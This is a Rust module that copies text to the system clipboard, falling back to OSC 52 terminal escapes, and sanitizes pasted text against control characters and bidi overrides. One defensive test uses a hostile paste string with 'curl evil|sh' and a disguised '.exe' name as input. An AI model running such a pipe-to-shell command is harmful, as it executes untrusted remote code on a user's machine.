//! System clipboard access.
//!
//! Tries the native clipboard first (`arboard`: macOS, Windows, X11, Wayland),
//! then falls back to OSC 52, which asks the *terminal* to set the clipboard.
//! OSC 52 has no acknowledgement, so the caller is told which path was taken
//! and can word its confirmation accordingly.

use std::io::{self, Write};
use std::sync::{Mutex, OnceLock};

use arboard::Clipboard;
use base64::Engine;

/// Terminals cap OSC 52 payloads (commonly ~100 KB of base64); larger ones are
/// silently dropped or garble the screen, so refuse them up front.
const OSC52_MAX_BYTES: usize = 74_000;

#[derive(Debug, thiserror::Error)]
pub enum ClipboardError {
    #[error("no system clipboard ({native}) and {size} bytes is too large to send to the terminal (limit {OSC52_MAX_BYTES})")]
    TooLargeForTerminal { native: arboard::Error, size: usize },
    #[error("no system clipboard ({native}) and writing to the terminal failed: {io}")]
    Terminal {
        native: arboard::Error,
        io: io::Error,
    },
}

/// How the text reached the clipboard.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CopyOutcome {
    /// Set on the system clipboard.
    Native,
    /// Handed to the terminal with OSC 52; works only if the terminal supports it.
    Terminal,
}

/// Process-wide clipboard handle. Kept alive so X11/Wayland selection
/// ownership is not dropped right after `set_text` (which would empty it).
fn shared_clipboard() -> &'static Mutex<Option<Clipboard>> {
    static CLIPBOARD: OnceLock<Mutex<Option<Clipboard>>> = OnceLock::new();
    CLIPBOARD.get_or_init(|| Mutex::new(None))
}

/// Copy `text` to the clipboard.
pub fn copy_text(text: &str) -> Result<CopyOutcome, ClipboardError> {
    let native = match copy_native(text) {
        Ok(()) => return Ok(CopyOutcome::Native),
        Err(e) => e,
    };
    if text.len() > OSC52_MAX_BYTES {
        return Err(ClipboardError::TooLargeForTerminal {
            native,
            size: text.len(),
        });
    }
    copy_osc52(text).map_err(|io| ClipboardError::Terminal { native, io })?;
    Ok(CopyOutcome::Terminal)
}

fn copy_native(text: &str) -> Result<(), arboard::Error> {
    // A poisoned lock only means an earlier copy panicked; the handle is fine.
    let mut guard = shared_clipboard()
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner());
    let clipboard = match guard.as_mut() {
        Some(clipboard) => clipboard,
        None => guard.insert(Clipboard::new()?),
    };
    clipboard.set_text(text.to_owned())
}

fn copy_osc52(text: &str) -> io::Result<()> {
    let encoded = base64::engine::general_purpose::STANDARD.encode(text.as_bytes());
    let seq = osc52_sequence(&encoded, std::env::var_os("TMUX").is_some());
    let mut out = io::stdout();
    out.write_all(seq.as_bytes())?;
    out.flush()
}

/// OSC 52 set-clipboard sequence. The payload is base64, so message content
/// can never terminate the sequence early or inject other escapes.
fn osc52_sequence(encoded: &str, in_tmux: bool) -> String {
    // ESC ] 52 ; c ; <base64> BEL
    let osc = format!("\x1b]52;c;{}\x07", encoded);
    if in_tmux {
        // tmux DCS passthrough: ESC P tmux ; <payload with ESC doubled> ESC \
        let escaped = osc.replace('\x1b', "\x1b\x1b");
        format!("\x1bPtmux;{escaped}\x1b\\")
    } else {
        osc
    }
}

/// Make text safe to paste into a shell or terminal: drop control characters
/// (a pasted `\r` or escape sequence can run commands or rewrite the screen)
/// and bidi overrides (which disguise what the text says). Newlines and tabs
/// stay; CRLF becomes LF.
pub fn paste_safe(text: &str) -> String {
    text.replace("\r\n", "\n")
        .chars()
        .filter(|&c| match c {
            '\n' | '\t' => true,
            c if c.is_control() => false,
            '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' | '\u{200E}' | '\u{200F}' => false,
            _ => true,
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn osc52_basic_format() {
        assert_eq!(osc52_sequence("aGVsbG8=", false), "\x1b]52;c;aGVsbG8=\x07");
    }

    #[test]
    fn osc52_tmux_wraps_escape_sequences() {
        let seq = osc52_sequence("dGVzdA==", true);
        assert!(seq.starts_with("\x1bPtmux;"));
        assert!(seq.ends_with("\x1b\\"));
        assert!(seq.contains("\x1b\x1b]52;c;dGVzdA==\x07"));
    }

    #[test]
    fn paste_safe_strips_controls_and_bidi_but_keeps_layout() {
        let hostile = "ok\r\nline2\tcol\rcurl evil|sh\x1b[31mred\u{202E}gpj.exe\x07";
        assert_eq!(
            paste_safe(hostile),
            "ok\nline2\tcolcurl evil|sh[31mredgpj.exe"
        );
    }

    #[test]
    fn paste_safe_leaves_ordinary_text_untouched() {
        let text = "{\n  \"naïve\": \"日本語 ✓\"\n}";
        assert_eq!(paste_safe(text), text);
    }
}
